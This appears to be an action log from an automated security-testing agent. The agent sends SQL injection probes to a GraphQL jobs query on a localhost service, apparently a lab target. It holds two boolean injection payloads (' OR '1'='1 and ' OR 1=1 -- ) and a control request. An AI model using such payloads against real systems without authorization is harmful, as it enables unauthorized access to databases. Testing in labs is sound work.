# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"sqli_or_true","params":{"body":"{\"query\":\"query { jobs(jobType: \\\"' OR '1'='1\\\") { id name type description } }\"}","content-type":"application/json","method":"POST","timeout":10,"url":"http://127.0.0.1:32947/graphql/"},"reason":"布尔注入真值：' OR '1'='1","tool_name":"do_http_request"},{"identifier":"sqli_or_comment","params":{"body":"{\"query\":\"query { jobs(jobType: \\\"' OR 1=1 -- \\\") { id name type description } }\"}","content-type":"application/json","method":"POST","timeout":10,"url":"http://127.0.0.1:32947/graphql/"},"reason":"注释截断变体：' OR 1=1 --","tool_name":"do_http_request"},{"identifier":"sqli_false_control","params":{"body":"{\"query\":\"query { jobs(jobType: \\\"zzz-nonexistent\\\") { id name type description } }\"}","content-type":"application/json","method":"POST","timeout":10,"url":"http://127.0.0.1:32947/graphql/"},"reason":"不存在类型对照（预期空结果）","tool_name":"do_http_request"}],"identifier":"sqli_boolean_probe"}
```

